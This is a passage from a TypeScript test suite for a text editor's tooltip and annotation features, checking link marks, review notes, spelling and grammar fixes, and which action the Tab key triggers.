    apply(h, { effects: [StateEffect.appendConfig.of(hovered), addNoteEffect.of(made as Exclude<typeof made, string>)], selection: { anchor: from + 4 } })
    apply(h, { effects: setHovered.of({ pos: other, side: 1 }) })
    const release = markLinkShown(link.id)
    assert.equal(tabAction(fake(h)), false)
    release()
    assert.equal(h.state.doc.toString(), doc)
    apply(h, { effects: setHovered.of(null) })
    const again = markLinkShown(link.id)
    assert.equal(tabAction(fake(h)), true)
    again()
  })

  test('a caret outside the words shows no tooltip and Tab has no target', () => {
    const h = withLink()
    apply(h, { selection: { anchor: 0 } })
    assert.deepEqual(tipsAtCaret(h.state), [])
    assert.equal(tabTarget(tipsAtCaret(h.state)), undefined)
  })

  test('the mouse over the words shows the tooltip, and not at the edge outside', () => {
    const h = withLink()
    assert.equal(tipsAtPoint(h.state, from + 3, 1).length, 1)
    assert.equal(tipsAtPoint(h.state, from, -1).length, 0)
    assert.equal(tipsAtPoint(h.state, to, 1).length, 0)
  })

  test('dismiss removes the mark and leaves the text', () => {
    const h = withLink()
    apply(h, { selection: { anchor: from + 4 } })
    tipsAtCaret(h.state)[0]?.actions.find(one => one.label === 'Dismiss')?.run(fake(h))
    assert.deepEqual(h.state.field(linksField), [])
    assert.equal(h.state.doc.toString(), doc)
    assert.deepEqual(tipsAtCaret(h.state), [])
  })

  test('a note has a dismiss and no Tab target', () => {
    const h = make(doc)
    const made = makeNote('n1', { kind: 'vague', text: 'This is vague.', quote: 'stores drafts in memory' }, doc, doc.indexOf('The server'))
    assert.equal(typeof made, 'object')
    apply(h, { effects: addNoteEffect.of(made as Exclude<typeof made, string>) })
    apply(h, { selection: { anchor: doc.indexOf('drafts') } })
    const items = tipsAtCaret(h.state)
    assert.equal(items[0]?.look, 'note')
    assert.equal(items[0]?.text, 'This is vague.')
    assert.deepEqual(items[0]?.actions.map(one => one.label), ['Dismiss'])
    assert.equal(tabTarget(items), undefined)
    items[0]?.actions[0]?.run(fake(h))
    assert.equal(h.state.field(notesField).length, 0)
  })

  test('a claim note is a fact to check, and a rephrase note is a recommendation', () => {
    const sentence = 'The editor sends the draft to the server and the server saves it to a file and then the hooks module reads the file and checks it for gaps.'
    const text = `Intro line.\n\n${sentence}`
    const short = 'The editor sends the draft to the server, which saves it to a file. The hooks module then reads the file and checks it for gaps.'
    const at = text.indexOf(sentence)
    const claim = makeNote('c1', { kind: 'claim', text: 'No such flag.', quote: 'checks it for gaps' }, text, at)
    const rephrase = makeNote('r1', { kind: 'long', text: 'Two ideas.', quote: 'sends the draft', rephrase: short }, text, at)
    assert.equal(typeof claim, 'object')
    assert.equal(typeof rephrase, 'object')
    const h = make(text)
    apply(h, { effects: [addNoteEffect.of(claim as never), addNoteEffect.of(rephrase as never)] })
    apply(h, { selection: { anchor: text.indexOf('checks it') } })
    assert.deepEqual(tipsAtCaret(h.state).map(one => one.look), ['check'])
    apply(h, { selection: { anchor: text.indexOf('sends the') + 2 } })
    const items = tipsAtCaret(h.state)
    assert.deepEqual(items.map(one => one.look), ['suggest'])
    assert.equal(tabTarget(items)?.label, 'Use rephrase')
  })

  test('overlapping marks all show, and Tab presses the first main action: the fix of the flag', () => {
    const h = withLink()
    const fixes = [{ label: 'guides', insert: 'guides' }]
    const diagnostic: FixDiagnostic = { from, to, severity: 'warning', message: 'A flag.', markClass: 'cm-spell', actions: fixActions(fixes), fixes }
    apply(h, setDiagnostics(h.state, [diagnostic]))
    apply(h, { selection: { anchor: from + 3 } })
    const items = tipsAtCaret(h.state)
    assert.deepEqual(items.map(one => one.title), ['Spelling', 'Link'])
    assert.equal(tabTarget(items)?.label, 'guides')
    tabTarget(items)?.run(fake(h))
    assert.ok(h.state.doc.toString().includes('Read the guides before'))
  })

  test('a spelling flag and a grammar flag on the same word each apply their own fix', () => {
    const h = make(doc)
    const spell = [{ label: 'guides', insert: 'guides' }]
    const grammar = [{ label: 'the', insert: 'the' }]
    const flag = (fixes: typeof spell, markClass: string): FixDiagnostic => ({ from, to, severity: 'warning', message: 'A flag.', markClass, actions: fixActions(fixes), fixes })
    apply(h, setDiagnostics(h.state, [flag(spell, 'cm-spell'), flag(grammar, 'cm-grammar')]))
    apply(h, { selection: { anchor: from + 3 } })
    const items = tipsAtCaret(h.state)
    assert.deepEqual(items.map(one => one.title), ['Spelling', 'Grammar'])
    items[0]?.actions[0]?.run(fake(h))
    assert.deepEqual(h.refused, [])
    assert.ok(h.state.doc.toString().includes('Read the guides before'))
  })

  test('a flag with only the word-list action has no Tab target', () => {
    const h = make(doc)
    const diagnostic: FixDiagnostic = {
      from,
      to,
      severity: 'warning',
      message: 'A flag.',
      markClass: 'cm-spell',
      actions: [{ name: 'Add to word list', apply: () => undefined }],
      fixes: [],
    }
    apply(h, setDiagnostics(h.state, [diagnostic]))
    apply(h, { selection: { anchor: from + 3 } })
    assert.equal(tabTarget(tipsAtCaret(h.state)), undefined)
  })
})
